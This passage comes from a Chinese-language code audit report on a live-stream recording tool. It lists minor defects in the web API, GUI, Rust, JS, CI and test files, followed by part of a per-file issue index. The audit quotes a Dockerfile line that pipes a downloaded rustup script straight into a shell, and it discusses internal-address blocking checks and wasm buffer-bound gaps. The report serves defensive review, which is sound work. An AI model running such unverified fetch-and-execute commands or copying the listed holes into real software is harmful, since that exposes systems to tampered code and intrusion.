  - **启动清理 `_scan_dirs` 未拒绝顶层 `src` 目录自身为链接/联结点**（`src/startup_cleanup.py:67-74`：`if src_root.is_dir(): for ... in os.walk(src_root)`，注释只说了 `followlinks=False` 不跟下级链接）：Python 语义中 `os.walk` 的 `followlinks=False` **仍会进入顶层根参数本身**指向的目标。若项目 `src` 被替换成指向外部源码树的 symlink/junction，基线失配清理会删外部目录里各 `__pycache__` 的字节码缓存（仅限 `.pyc/.pyo` 缓存不删 `.py` 源文件）。建议进入循环前加 `if not src_root.is_symlink() and not src_root.is_junction():` 守卫（常规内层与 `__pycache__` 自身链接 M-08 已修好）。
  - **`ffmpeg_master_download._probe` 的 `stream=True` `requests.get` 未用 `with`**（`src/ffmpeg_master_download.py:410-441`：当前主调用点已在 `:748-752` 关闭响应，但若中间状态判断抛非预期异常则连接只靠 GC 回收）：建议改 `with requests.get(...) as response:` 包裹。成本：低。
  - **非 GUI 多 CLI 实例并发写同一 `streamget.log` 无跨进程轮转互斥**（`src/logger.py:34-40` 注释记录了 GUI 父进程与 CLI 双开同一文件会因 `WinError 32` 致轮转失败丢日志的实测事故，并通过 `DLR_GUI_PARENT` 隔离了 GUI；但普通两个 CLI 进程之间没有隔离或文件锁，`:222,237` 仍共用文件名）：若用户同时跑两个非 GUI 实例，Windows 下仍可能触发同一 `os.rename` 竞争。建议按进程 PID 区分非 GUI 实例日志名或明确文档限制单实例。成本：低～中。

### L-07 Web 后端小契约、并发与输入细节族
- **位置 / 类型**：缺陷/安全细节 / 轻微。
  - **`toggle_room` 启用房间时绕过 `validate_room_target`/`format_url_line` 写入口（主控已从 P05 报的 M 降级为 L）**（`src/web_api.py:1051-1074`：仅 `normalize_url` 后直接拼 `new_raw` 调 `_main.update_file`；而 add/update/quality 端点都走 `validate_room_target`，`web_config.py:228-229` 注释称 `format_url_line` 是「`URL_config.ini` 的唯一写入口」）：主控 `TestClient` 实测对预置注释行 `# http://127.0.0.1:8080/internal.flv` 调 `POST /api/rooms/toggle` 返回 **200** 并成功把该行取消注释。**但下游实际内网请求被现有防线拦住**：`main.py:5679` 虽按 `.flv` 后缀放行该行进解析，录制前 `select_source_url`（`main.py` 选源调用）与探针入口均强制调用 `internal_stream_target_reason(url, proxy_addr)`（`src/stream_select.py` 注释明写「命中即一个字节都不发」），因此**未构成实际内网请求通路**——剩余问题是写入口校验不一致，可把任意畸形/内网字符串解禁写进配置文件。建议 `toggle_room` 在 `req.enable=True` 前调用 `validate_room_target` 保持四端点一致。
  - **登录明文密码升级哈希忽略写盘失败仍签发 token**（`src/web_api.py:755-765`：`:761` `_ = update_config_line(...)` 丢弃布尔返回，随后无条件失效缓存并改内存副本）：主控桩 `update_config_line` 返回 False 实测 `/api/login` 仍 **200** 发 token、磁盘仍为明文口令。影响：只读配置盘上「首次登录自动升级哈希落盘」静默未生效但用户无感知。建议检查返回值，失败记 warning 且不篡改内存缓存状态。
  - **`set_language` 在写文件锁外修改全局语言内存态**（`src/web_api.py:1372-1384`：`:1373` `set_language` 先于 `:1378` `with _main.file_update_lock:`，回滚 `:1383` 也在锁外）：分区用受控双线程交错实测两接口都 200 但内存语言与文件落盘语言不一致。考虑到需管理员两个并发请求在毫秒级交错、后果仅为语言显示分叉且可随时切回恢复，主控从 P05 报的 M 降级为 L（见 §7.2）。建议先写盘成功再提交内存态，或把生效计算+写盘+提交整体放入同一把锁（保持函数内「生效码落盘」意图）。
  - **图标上传成功响应回显服务器绝对路径**（`src/web_api.py:1531` `return {"ok": True, "path": str(target), ...}`，`target` 为服务器安装全路径）：已登录会话可见服务器目录结构（`.html` 文件名可落盘但回读 `/favicon.ico` 强制 `image/x-icon` + `nosniff`，P05 核实无同源脚本执行面，XSS 不成立）。建议只返回固定成功标识或文件名。
  - **IPv6 离线内网判据漏已废弃 site-local `fec0::/10`**（`src/web_config.py:415` `_internal_ip_reason` 未查 `addr.is_site_local`）：主控在本机 Python 3.15 实测 `ipaddress.ip_address("fec0::1")` 的 `is_private=False`、`is_site_local=True`（`standalone` 副本与主线同样未拦，两侧一致非差分遗漏）。RFC 3879 已废弃该段但部分旧内网仍可路由，建议显式拦截 `addr.is_site_local` 或 `ip_network("fec0::/10")`。
- **建议**：逐项补对应小测试，成本均为低。

### L-08 前端 `web/app.js` 与入口 HTML 小缺陷族
- **位置 / 类型**：前端逻辑/易用性细节 / 轻微。
  - **增删画质选项后不刷新直播间列表行内画质下拉**（`web/app.js:1498` 起 `addQualityOption` / `removeQualityOption` 只保存并重绘画质管理面板，`loadRooms` 不在其调用链）：分区静态调用链核证新增档位在下方房间行 `<select>` 不可见、已删档位仍可误选，需切 tab 或刷新自愈。建议保存成功后若房间视图可见则触发 `loadRooms()` 或局部重建行内下拉。
  - **动态 password 输入缺 `autocomplete` 属性、登录框 aria-label 不随语言更新**（`web/app.js:1624` 设 `inputType='password'`、`:1650` 拼 `<input>` 无 `autocomplete`；`web/index.html:47` 登录框硬编码 `aria-label` 中文）：若浏览器密码管理器把登录口令自动填入配置页的 Cookie/token 密码框，因旧值是 `'***'` 会被判定为已修改，保存时把真实凭据覆盖成 Web 登录密码（具体是否触发取决于各浏览器/密码管理器策略，标「待真浏览器确认」）；英文界面下登录框无障碍标签仍为中文。建议配置页动态 password 框统一加 `autocomplete="new-password"`、登录框加 `autocomplete="current-password"` 并把 aria-label 纳入 `applyTranslations`。
  - **语言切换后弹幕筛选下拉首项与已入缓冲译文不更新**（`web/app.js:1312` 把 `t('danmaku.truncated')` 译文固化进 `dmMessages` 缓冲，`:1299-1301` 选项重建分支在 `data.error === 'danmaku_unavailable'` 早退路径到不了）：弹幕接口异常时切语言首项「全部房间」停在旧语言。建议存标记位在渲染时调 `t()`，语言切换时重置筛选选项缓存。
  - **根目录 `index.html` 播放格式按整串 `includes` 判断**已在 L-04 合并列出（`index.html:209,247`），此处不重复计位置。
- **建议**：配合前端 `.mjs` 测试（`node:vm` DOM 桩现有测试结构已很成熟）补对应用例。成本：低。

### L-09 GUI 线程共享、渲染与文件写入小缺陷族
- **位置 / 类型**：缺陷/质量细节 / 轻微。
  - **`_queue_log` 注释称「线程安全」但与主线程列表换表无锁共享**（`src/gui_qt/main_window.py:1015-1022`：后台弹幕 tail 线程直接 `self._pending_log_lines.append(...)`，主线程 `_flush_pending_lines` 做 `batch = self._pending_log_lines; self._pending_log_lines = []`）：append 本身原子，但列表换表瞬间 append 到已被摘下的旧列表尾部的日志会在主线程遍历结束后丢失（偶发丢高并发告警行，非崩溃）。建议用一把 `threading.Lock` 包住 append 与换表，或统一改经信号参数把日志行投递到主线程 append。
  - **弹幕页渲染 `time.localtime` 漏捕 `OSError`，以及每秒全量重绘强制滚底**（`src/gui_qt/pages/danmaku.py:280-283` 只捕 `ValueError, OverflowError`；主控实测 `time.localtime(1e18)` 在 Windows 抛 `OSError` errno 22；`:272-276` 每次刷新 `self.stream.clear()` 后逐条 `insertHtml` 并把光标移到末尾）：前者需本地弹幕 JSONL 被写入损坏超大 `ts`（正常监控写的是当前时间戳，非外部直接可控，故从 P11 报的 M 降为 L）才触发渲染异常沿 Qt 槽弹崩溃框；后者在弹幕活跃期每秒重建文档并销毁用户选区，导致用户无法选中复制历史弹幕。建议 except 补 `OSError`、入库前 `as_float` 收敛 ts；渲染改为增量 append（超上限删顶块）且用户正在选择文本时不强制滚底。
  - **GUI 强杀/异常退出缺少录制子进程兜底回收**（`src/gui_qt/app.py:118-127` 只在正常 `quit_application` 链走 `shutdown_async`；无 `atexit` 或 Windows Job Object `KILL_ON_JOB_CLOSE`）：若 GUI 被任务管理器强杀或崩溃（`main.py` 子进程脱离 GUI 控制台独立进程组启动），子进程继续循环监测拉流直到磁盘满。建议加幂等 `atexit` 兜底或 Windows Job Object 绑定父子生命周期（Linux 可由子进程监测父 PID 存活实现）。
  - **图标/字体副本覆盖写非原子，字体复制无大小上限且失败残留半文件**（`src/ui_icons.py:172-175` `target.write_bytes(data)`、`src/ui_fonts.py:96` `shutil.copy2(src, target)` 失败仅 warning 返回 None 不清残缺目标）：同名重复导入时写盘中途失败会把原本可用的旧副本截断坏。建议改同目录临时文件 + `os.replace` 原子替换，字体导入先查 `getsize` 上限并在 except 中清理残缺 `target`。
- **建议**：按项补小修复与 offscreen 单测。成本：低～中。

### L-10 Rust、协议、签名 JS 与 Cargo 元数据小缺陷族
- **位置 / 类型**：缺陷/质量细节 / 轻微。
  - **Rust `host_in_platform_list` 漏改 `trim()` 与 Python `strip()` 差分**（`rust/src/lib.rs:484-488` `entry.trim()`，而 `clean_name` 在同提交已改 `trim_matches(py_isspace)`）：主控实测 `host_in_platform_list("https://douyu.com/x", ["\x1cdouyu.com\x1c"])` Rust 返回 False，Python `.strip()` 后为 `douyu.com` 应返回 True（在 `\x1c-\x1f` 控制空白字符上差分）。建议改 `.trim_matches(py_isspace)` 并重编扩展。
  - **Python Tars 解析递归深度无显式上限**（`src/platforms/_tars.py:121-142` `_skip` ↔ `_skip_to_struct_end` 递归无深度计数，而 Rust 侧有 `TARS_MAX_DEPTH=256`）：主控用 2,000 层嵌套 `STRUCT_BEGIN` 实测抛 **`RecursionError`** 而非约定 `ValueError`（上层 `decode_message` 的 `except Exception` 能吸收不致崩，但直接消费 Tars 流对象时收到契约外异常类型）。建议给 `TarsInputStream` 加深度计数上限（如 256）超限抛 `ValueError`。
  - **Twitch `_line_buf` 只在 `start()` 清零，内部 WebSocket 重连回调不清**（`src/platforms/twitch.py:43-44` 注释写「重连后不得把上次连接的半行拼到新连接首行」并把 `_line_buf=""` 放在 `start()`，`:78-81` `_on_ws_ready` 未清）：主控 Grep 确认 `ws_client.py` 重连成功后（`:238-239`）只调 `self._on_ready()` 不重调 `start()`；主控实测在 `_line_buf` 残留半行后调用 `_on_ws_ready()` 缓冲原样保留 → 重连后首条 IRC 消息会拼上前半段残行导致首条误解析。另 Twitch 的 `_line_buf` 字节上限与 `start()` 清零主体（上轮 M-20 子项）已修。建议在 `_on_ws_ready` 中也置 `self._line_buf = ""` 并同步注释。
  - **`migu.js` 第 9 次 `malloc` 未判 0 与 `UTF8ToString` 无缓冲长度上界**（`src/javascript/migu.js:351-352` `midPtr2 = exports.malloc(midLen+1); stringToUTF8(midValue, midPtr2)` 未做判零检查——而前 8 个指针在 `:326` 已判并附 `:325`「不判零会写到 wasm 线性内存首地址」注释；`:196-203` `UTF8ToString(offset)` 扫描到整个 `view.byteLength` 而非分配的 128 字节上限（`midPtr`/`outPtr` 在 `:323-324` 各 `malloc(128)`））：远端 wasm 异常把输出写满 128B 不加 NUL 时会跨缓冲拼入相邻堆块数据；`midPtr2` 为 NULL 时会把 `mid` 写到线性内存 0 地址。P12 合成 wasm 令第 9 次 malloc 返 0 实测未抛错且返回带签名 URL（主控 Read 源码确认判零遗漏属实）。建议给 `UTF8ToString` 加 `maxBytes` 参数（读 mid/out 传 128，满仍未见 NUL 抛错），把 `midPtr2` 纳入判零检查。**注意：修改任何 `src/javascript/*.js` 后必须按 `js-signature-pin-byte-parity` 流程同步更新 `src/utils.py::_JS_SHA256_EXPECTED` 钉定值，不能反向让钉定迁就篡改。**
  - **`rust/Cargo.toml` `license-file` 指向不存在的路径**（`rust/Cargo.toml:14` `license-file = "LICENSE"`，主控实测 `rust/LICENSE` 不存在、根目录才有 `LICENSE`）：`cargo build` 不检查所以日常编译没事，但 `cargo package` 会因缺 license 文件失败。建议改 `license-file = "../LICENSE"` 或核对根 LICENSE（项目为 `MITNC-1.0` 非标准 SPDX 标识）后配置一致字段。成本：极低。

### L-11 CI/供应链、ignore、辅助脚本与 Hook 小项族
- **位置 / 类型**：配置/质量/备案 / 轻微。
  - **`ruff` 三面版本收敛无自动锁，当前本地 venv 已漂移**（`.github/workflows/ci.yml` const `ruff_version=0.17.6`、`.pre-commit-config.yaml:36` `rev: v0.17.6`、本地 venv `ruff 0.17.8`；`scripts/check_workflow_constants.py:21-22` `CONST_KEYS` 只查 `python_build`/`node_version`）：CI const 与 pre-commit rev 目前恰好相等但无任何测试断言相等，本地 venv 已高出 CI（另 mypy 本地 2.5.0 vs CI 2.4.1、ty 本地 1.5.0 vs CI 1.2.0，见 §2.3）。建议在 `test_pre_commit_config.py` 或 `check_workflow_constants.py` 加 `pre-commit ruff rev` ↔ `ci.yml ruff_version` 相等断言，并由用户在普通终端同步 venv 工具版本（沙箱内禁止批量 pip 重装）。
  - **已跟踪的 `config/config.ini` 无 staged 凭据扫描钩子**（`.pre-commit-config.yaml:17-30` 通用钩子只有空白/YAML/TOML/大文件检查；`ci.yml` static 步骤无凭据键值检查）：`config.ini` 基线当前敏感值全空（P14 逐键核证），但 `.gitignore` 对已跟踪文件无效，开发者本地填真 Cookie 后没有工具拦截提交（仅有 AGENTS 注释提醒）。建议加一个轻量 local pre-commit 钩子解析暂存版 `:config/config.ini` 断言 Cookie/密码/token/SMTP/`web_password` 键值为空。成本：低。
  - **`.dockerignore` 漏排 `*.so`/`*.pyd`/`coverage.xml`/`*.log.*`（不遮蔽镜像内扩展，仅上下文冗余）**（`.dockerignore` Python 字节/构建段与 `.gitignore:16-18,63,238` 对比）：主控 Read `Dockerfile:179`（先 `COPY . ./`）与 `:182`（后 `COPY --from=builder ... /ext/src/ /app/src/`）确认镜像自编译 `.so` 在宿主 `.so` **之后**覆盖，所以不会像常规先 COPY 后 build 那样遮蔽镜像内产物；残余影响是把开发者本地编译的数百 MB 二进制和覆盖率/轮转日志带进构建上下文拖慢传输并留在镜像层冗余里（`.pyd` Windows 文件在 Linux 容器虽不可加载但占体积）。建议在 `.dockerignore` 补齐这 4 类规则。
  - **`Dockerfile` rustup 安装用未钉哈希的 `curl | sh`，`PYTHON_VERSION` 参数无白名单**（`Dockerfile:64` `curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- ...` 在 builder 以 root 执行未验 SHA256，而同文件下方 NodeSource 脚本已按纪律钉 SHA256 并在注释中批评过 `curl|sh` 风险；`:12` `ARG PYTHON_VERSION=3.14` 直接插入 `:20` `FROM python:${PYTHON_VERSION}-slim-bookworm` 未像 `NODE_MAJOR` 那样做 `case` 白名单校验）：建议先下载 `rustup-init` 按架构钉 SHA256 再执行，并对 `PYTHON_VERSION` 加 `3.14|3.15` 白名单 case。
  - **`compile_po.py --check` 只比 `.mo` 字节不比 `msgstr` 占位符（当前存量占位符 0 错误）**：主控/P14 内存解析确认四语目录各 **913 键、键集合两两差集 0、空译文 0、现有 `msgstr` 与 `msgid` 的 `{}`/`%` 占位符差异为 0**（当前完全健康）；但未来译者漏写 `{name}`（`.format` 不会抛错，只静默丢参数）或写错占位符名时，`--check` 与测试都不拦（`i18n.py` `tr()` 对格式化异常还会静默回退中文模板）。建议在 `--check` 或 `test_i18n.py` 加占位符集合一致性断言（预防性缺口）。
  - **`scripts/spike_arm64_static_ffmpeg.sh` JSON 报告未转义插值且 `FFMPEG_VERSION` 可路径拼接**（`:40`、`:213`、`:258`、`:307-322`：实验性 arm64 spike 脚本中 `FFMPEG_VERSION` 非自动选取时未校验数字点号形状即拼进 `ffmpeg-${FFMPEG_VERSION}.tar.xz`，JSON 报告用未转义 heredoc 直接插 `${FFMPEG_VERSION}`/`${OUT_DIR}`）：仅本地自执行实验脚本影响小，建议用 `^[0-9]+\.[0-9.]+$` 校验版本并用 Python `json.dumps` 生成报告。
  - **`StopRecording.vbs` 有残留或失败仍最终 `WScript.Quit(0)` 与 `agent_hook_guard.py` PostToolUse 只认 `tool_name`**（`StopRecording.vbs` UTF-16LE 行号 `:103` 主流程末尾统一 `Quit(0)`，即便 `:137-142` 提示仍有残留或 `taskkill` 失败计数非零，`-y` 自动化调用方按退出码判成败会拿到假成功——`Quit(1)` 只出现在 `:76` 对象创建失败时；`scripts/agent_hook_guard.py:768` `tool_name = event.get("tool_name", "")` 在同一区块 `:764` 已兼容 `filePath` 驼峰字段的情况下不兼容 `toolName`）：VBS 建议失败时 `Quit(1)`（或给 `-y` 模式单独退出码）并同步调用文档；Hook 建议写 `event.get("tool_name") or event.get("toolName", "")`（Hook 本身已声明只服务 `.qoder` 宿主，此条影响极小）。
- **建议**：按项做轻量收口即可；第三方 action 浮动 tag（`MIN-17`）与 `trivy` 默认 advisory 模式在仓内 workflow 注释中已有明确出处备案，按白名单规则不列为新缺陷（见 §7.2 口径说明）。

### L-12 测试卫生门禁判据过松与弱断言测试族
- **位置 / 类型**：测试质量（测试门禁漏检/弱断言）/ 轻微。
  - **测试卫生 R1 stdlib 改写门禁漏裸模块名与深路径 patch**（`tests/test_test_hygiene.py:176-187` 附近只认 `ast.Attribute` 目标或首段受限模块字符串）：P15 直接调用其 `_module_body_mutation_calls` 实测 `monkeypatch.setattr(os, "remove", fake)` 与 `patch.object(os, "replace", fake)` 返回空（不拦）；另全仓现存 **11 处** `patch("src.stream_select.time.sleep", ...)` 深路径 patch（如 `tests/test_main_fixes.py:369,412,420,431,446`、`tests/test_stream_select.py:871,937,1274,1286,1299,1509`，分区 Read 核实）在上下文内改的是全进程唯一 `time` 模块本体的 `sleep`，文件自身注释也已备案深路径未覆盖。
  - **R10 join 后线程退出锁只数 `is_alive` 属性出现次数，且自检与线上判据函数分叉**（`tests/test_test_hygiene.py:1484-1500` vs `:1544-1565`）：主控 Read 两函数确认 `:1497` 用 `[n for n in ast.walk(func) if isinstance(n, ast.Attribute) and n.attr == "is_alive"]` 计数——`assert t.is_alive()`（断言线程**还**活着的错误极性）或裸表达式 `t.is_alive` 也计入合规；同时 `_r10_offenders`（`:1491-1492`）比自检用 `_r10_offenders_from_tree`（`:1559`）多了一个 `or getattr(node.func.value, "attr", "") in thread_names` 分支，注释声称「同判据」却实现不一致。
  - **自比较恒真弱断言 2 处**（`tests/test_spider.py:366` `assert md5("test") == md5("test")`——同文件 `:358,362` 已有已知答案 KAT 锚点缓解；`tests/test_xhs_live_links.py:322` `assert parse_xhs_live_url(url) == parse_xhs_live_url(url)`——纯函数两次同输入必等，未钉固定期望结果）：主控 Read 核实存在。`test_test_hygiene.py` R11 判据放行 `1 == 1` 类自比较。建议改为钉固定期望 dict / 已知摘要值，并把左右 AST 相同的 `Compare` 纳入 R11 排除。
  - **测试内 9 处 `subprocess.run` 未传 `timeout=`，被拉子进程挂死可无限期拖死 pytest**（主控用 AST 扫描全部 `tests/test_*.py` 并逐处核对 `keywords` 无 `timeout` 精确计数 = **9 处**，完整清单）：
    `tests/test_agent_hook_guard.py:337,447,463`（3 处）、`tests/test_build_exe.py:1400`、`tests/test_check_coverage.py:480`、`tests/test_ci_retry_action.py:345`、`tests/test_regression_gates.py:401`、`tests/test_run_gates.py:100`、`tests/test_scripts_error_paths.py:431`。建议统一补 `timeout=15`～`30`（捕获 `TimeoutExpired` 清理后判失败），避免 CI job 级超时成为唯一兜底。
  - **内置语言缺失时用 `pytest.skip` 掩藏装载退化**（`tests/test_gui_qt_window.py:171-173`：`language_combo.findData(target) < 0` 时 `pytest.skip("目标语言目录未装载")`）：`en_US`/`zh_CN` 是仓内固定内置语言，若 GUI 下拉装载退化漏掉其中一项，单用例以 skip 收场而非变红；CI 的 `--co` 收集闸门只查收集期不查运行期单条 skip。建议改为 `assert index >= 0`（Qt 依赖跳过已由模块级 `importorskip(exc_type=ImportError)` 承担）。
  - **正向核查通过项（说明本项不扩大为全测试脏）**：全 `tests/` 的 `pytest.importorskip` 共 6 处全部正确传了 `exc_type=ImportError` 且探测 `PySide6.QtGui`/`QtWidgets` 子模块（0 违规）；`patch.dict(os.environ)` 实际代码 0 处（仅注释提及）；try/except 吞断言初筛命中经核实均有二次断言非假绿；`_R9_ZERO_COLLECTION_SANCTIONED` 与实际零收集文件双向差集为 0；源码注释中具名 `tests/test_*.py::test_*` 悬空回归锁引用实测为 **0**（唯一不存在的 `test_x.py` 是 hook guard 里的格式占位示例）；4 个 `.mjs` 的 skip/todo/空 catch 吞断言均为 0，且与 `ci.yml` 登记一致。
- **建议**：R1/R10/R11 收紧判据时让自检函数与线上函数共用同一个实现函数（消除 `:1544` 重复副本漂移）；9 处 `subprocess.run` 统一加 timeout。成本：低～中。

---

## 6. 逐文件问题索引

> 满足「逐文件记录问题」要求：下表覆盖本轮逐行精读的**全部 132 个源/配置文件（67,209 行）**，按文件列出对应的问题编号与一句话结论。每条问题的精确行号或行号范围、问题类型、严重程度（S/M/L 分组标题即标明，各条 `类型` 字段亦写明）与修复建议在 §3～§5 对应编号条目中给出，此处不重复粘贴全文以免产生两份不一致的事实。`L-*` 为多子项族，文件在某 L 族中出现表示「该文件包含此族下的至少一处位置」，具体行号请对照该 L 族条目内以文件名为前缀的位置说明。「无发现」表示已读满该文件全部行并做了卫生扫描，未记录到问题。

| 文件（含已读行数） | 涉及问题编号 | 一句话结论 |
| --- | --- | --- |
| `.coveragerc-concurrency`（已覆盖 69 行） | — | 无发现（已覆盖 69 行） |
| `.dockerignore` | L-11 | 见 §3–§5 对应编号条目 |
| `.gitattributes`（已覆盖 21 行） | — | 无发现（已覆盖 21 行） |
| `.github/ISSUE_TEMPLATE/bug.yml`（已覆盖 89 行） | — | 无发现（已覆盖 89 行） |
| `.github/ISSUE_TEMPLATE/bug_en.yml`（已覆盖 89 行） | — | 无发现（已覆盖 89 行） |
| `.github/ISSUE_TEMPLATE/feature.yml`（已覆盖 38 行） | — | 无发现（已覆盖 38 行） |
| `.github/ISSUE_TEMPLATE/feature_en.yml`（已覆盖 37 行） | — | 无发现（已覆盖 37 行） |
| `.github/ISSUE_TEMPLATE/question.yml`（已覆盖 61 行） | — | 无发现（已覆盖 61 行） |
| `.github/ISSUE_TEMPLATE/question_en.yml`（已覆盖 61 行） | — | 无发现（已覆盖 61 行） |
| `.github/actions/retry/action.yml`（已覆盖 129 行） | — | 无发现（已覆盖 129 行） |
| `.github/workflows/build-release.yml` | S-01, M-26 | 见 §3–§5 对应编号条目 |
| `.github/workflows/ci.yml` | M-23, L-11 | 见 §3–§5 对应编号条目 |
| `.github/workflows/docker-publish.yml`（已覆盖 210 行） | — | 无发现（已覆盖 210 行） |
| `.github/workflows/issue-translator.yml`（已覆盖 43 行） | — | 无发现（已覆盖 43 行） |
| `.github/workflows/trivy.yml`（已覆盖 90 行） | — | 无发现（已覆盖 90 行） |
| `.gitignore` | M-46 | 见 §3–§5 对应编号条目 |
| `.pre-commit-config.yaml` | L-11 | 见 §3–§5 对应编号条目 |
| `Dockerfile` | M-22, L-11 | 见 §3–§5 对应编号条目 |
| `StopRecording.vbs` | M-44, L-11 | 见 §3–§5 对应编号条目 |
| `build_exe.py` | S-01, M-20, M-21, L-05, L-06 | 见 §3–§5 对应编号条目 |
| `config/URL_config.ini` | M-46 | 见 §3–§5 对应编号条目 |
| `config/config.ini`（已覆盖 173 行） | — | 脱敏基线模板核对通过，当前敏感键值均为空（凭据排除钩子缺口见 L-11） |
| `docker-compose.yaml` | M-22 | 见 §3–§5 对应编号条目 |
| `gui.py`（已覆盖 54 行） | — | 无发现（已覆盖 54 行） |
| `i18n.py`（已覆盖 401 行） | — | 无发现（已覆盖 401 行） |
| `index.html` | L-04 | 见 §3–§5 对应编号条目 |
| `main.py` | M-27, M-29, M-30, M-31, M-32, M-33, M-36, M-37, L-01, L-05 | 见 §3–§5 对应编号条目 |
| `msg_push.py` | M-13, L-01 | 见 §3–§5 对应编号条目 |
| `pyproject.toml` | M-32 | 见 §3–§5 对应编号条目 |
| `pyrightconfig.json` | M-16 | 见 §3–§5 对应编号条目 |
| `requirements.txt`（已覆盖 40 行） | — | 无发现（已覆盖 40 行） |
| `rust/Cargo.toml` | L-10 | 见 §3–§5 对应编号条目 |
| `rust/rust-toolchain.toml`（已覆盖 6 行） | — | 无发现（已覆盖 6 行） |
| `rust/src/lib.rs` | M-40, M-41, L-10 | 见 §3–§5 对应编号条目 |
| `scripts/_ci_web_smoke.sh`（已覆盖 120 行） | — | 无发现（已覆盖 120 行） |
| `scripts/agent_hook_guard.py` | M-42, M-43, L-11 | 见 §3–§5 对应编号条目 |
| `scripts/check_annotations.py` | M-24 | 见 §3–§5 对应编号条目 |
| `scripts/check_coverage.py`（已覆盖 608 行） | — | 无发现（已覆盖 608 行） |
| `scripts/check_runtime_pins.py` | S-01 | 见 §3–§5 对应编号条目 |
| `scripts/check_skill_agents_consistency.py`（已覆盖 263 行） | — | 无发现（已覆盖 263 行） |
| `scripts/check_version.py`（已覆盖 226 行） | — | 无发现（已覆盖 226 行） |
| `scripts/check_workflow_constants.py` | L-11 | 见 §3–§5 对应编号条目 |
| `scripts/compile_po.py` | L-11 | 见 §3–§5 对应编号条目 |
| `scripts/douyin_live_recorder_standalone.py` | S-02, M-52, M-53, M-54 | 见 §3–§5 对应编号条目 |
| `scripts/extract_i18n_strings.py`（已覆盖 218 行） | — | 无发现（已覆盖 218 行） |
| `scripts/report_bundle_size.py`（已覆盖 252 行） | — | 无发现（已覆盖 252 行） |
| `scripts/run_gates.py` | M-17, M-18 | 见 §3–§5 对应编号条目 |
| `scripts/smoke_test.py` | M-25, L-05 | 见 §3–§5 对应编号条目 |
| `scripts/smoke_web.json` | M-25 | 见 §3–§5 对应编号条目 |
| `scripts/spike_arm64_static_ffmpeg.sh` | L-11 | 见 §3–§5 对应编号条目 |
| `scripts/sync_metadata.py` | M-18, M-19, L-05 | 见 §3–§5 对应编号条目 |
| `scripts/sync_version.py` | L-05 | 见 §3–§5 对应编号条目 |
| `src/__init__.py`（已覆盖 100 行） | — | 无发现（已覆盖 100 行） |
| `src/_dlr_core.pyi`（已覆盖 50 行） | — | 14 个导出签名与 Rust 对齐，0 差；但 Rust 实现差分见 M-40/M-41（L-10 关联备注） |
| `src/async_http.py` | L-05 | 见 §3–§5 对应编号条目 |
| `src/base.py`（已覆盖 114 行） | — | 无发现（已覆盖 114 行） |
| `src/collector.py`（已覆盖 655 行） | — | 无发现（已覆盖 655 行） |
| `src/config_bool.py`（已覆盖 50 行） | — | 无发现（已覆盖 50 行） |
| `src/config_io.py` | M-27, M-28 | 见 §3–§5 对应编号条目 |
| `src/config_read.py`（已覆盖 124 行） | — | 无发现（已覆盖 124 行） |
| `src/cookie_cache.py` | L-02 | 见 §3–§5 对应编号条目 |
| `src/danmaku_monitor.py` | L-02 | 见 §3–§5 对应编号条目 |
| `src/ffmpeg_install.py` | L-06 | 见 §3–§5 对应编号条目 |
| `src/ffmpeg_linux_download.py` | L-06 | 见 §3–§5 对应编号条目 |
| `src/ffmpeg_master_download.py` | L-06 | 见 §3–§5 对应编号条目 |
| `src/ffmpeg_proc.py`（已覆盖 319 行） | — | 无发现（已覆盖 319 行） |
| `src/gui_qt/__init__.py`（已覆盖 13 行） | — | 无发现（已覆盖 13 行） |
| `src/gui_qt/app.py` | L-09 | 见 §3–§5 对应编号条目 |
| `src/gui_qt/danmaku_monitor.py`（已覆盖 225 行） | — | 无发现（已覆盖 225 行） |
| `src/gui_qt/main_window.py` | M-48, M-51, L-09 | 见 §3–§5 对应编号条目 |
| `src/gui_qt/pages/__init__.py`（已覆盖 10 行） | — | 无发现（已覆盖 10 行） |
| `src/gui_qt/pages/config.py`（已覆盖 92 行） | — | 无发现（已覆盖 92 行） |
| `src/gui_qt/pages/danmaku.py` | L-09 | 见 §3–§5 对应编号条目 |
| `src/gui_qt/pages/dashboard.py`（已覆盖 188 行） | — | 无发现（已覆盖 188 行） |
| `src/gui_qt/pages/quality.py`（已覆盖 199 行） | — | 无发现（已覆盖 199 行） |
| `src/gui_qt/pages/runlog.py`（已覆盖 67 行） | — | 无发现（已覆盖 67 行） |
| `src/gui_qt/quality_monitor.py`（已覆盖 109 行） | — | 无发现（已覆盖 109 行） |
| `src/gui_qt/recorder.py` | M-49, M-50 | 见 §3–§5 对应编号条目 |
| `src/gui_qt/settings_dialog.py` | M-47 | 见 §3–§5 对应编号条目 |
| `src/gui_qt/shared.py`（已覆盖 453 行） | — | 无发现（已覆盖 453 行） |
| `src/gui_qt/theme.py`（已覆盖 505 行） | — | 无发现（已覆盖 505 行） |
| `src/gui_qt/tray.py`（已覆盖 154 行） | — | 无发现（已覆盖 154 行） |
| `src/gui_qt/widgets.py`（已覆盖 398 行） | — | 无发现（已覆盖 398 行） |
| `src/http_config.py`（已覆盖 58 行） | — | 无发现（已覆盖 58 行） |
| `src/javascript/haixiu.js`（已覆盖 541 行） | — | 无发现（已覆盖 541 行；stdout 纯净性与参数编码已核） |
| `src/javascript/liveme.js`（已覆盖 429 行） | — | 无发现（已覆盖 429 行） |
| `src/javascript/migu.js` | L-10 | 见 §3–§5 对应编号条目 |
| `src/javascript/x-bogus.js`（已覆盖 564 行） | — | 无发现（已覆盖 564 行） |
| `src/log_archive.py`（已覆盖 416 行） | — | 无发现（已覆盖 416 行） |
| `src/logger.py` | M-02, M-32, L-06 | 见 §3–§5 对应编号条目 |
| `src/node_install.py` | L-06 | 见 §3–§5 对应编号条目 |
| `src/notify.py` | L-03, L-05 | 见 §3–§5 对应编号条目 |
| `src/platforms/__init__.py`（已覆盖 9 行） | — | 无发现（已覆盖 9 行） |
| `src/platforms/_tars.py` | M-40, L-10 | 见 §3–§5 对应编号条目 |
| `src/platforms/_xbogus.py`（已覆盖 151 行） | — | 无发现（已覆盖 151 行） |
| `src/platforms/bilibili.py`（已覆盖 391 行） | — | 无发现（已覆盖 391 行） |
| `src/platforms/douyin.py`（已覆盖 273 行） | — | 无发现（已覆盖 273 行） |
| `src/platforms/douyu.py`（已覆盖 188 行） | — | 无发现（已覆盖 188 行） |
| `src/platforms/huya.py`（已覆盖 215 行） | — | 无发现（已覆盖 215 行） |
| `src/platforms/twitch.py` | L-10 | 见 §3–§5 对应编号条目 |
| `src/proto/__init__.py`（已覆盖 2 行） | — | 无发现（已覆盖 2 行） |
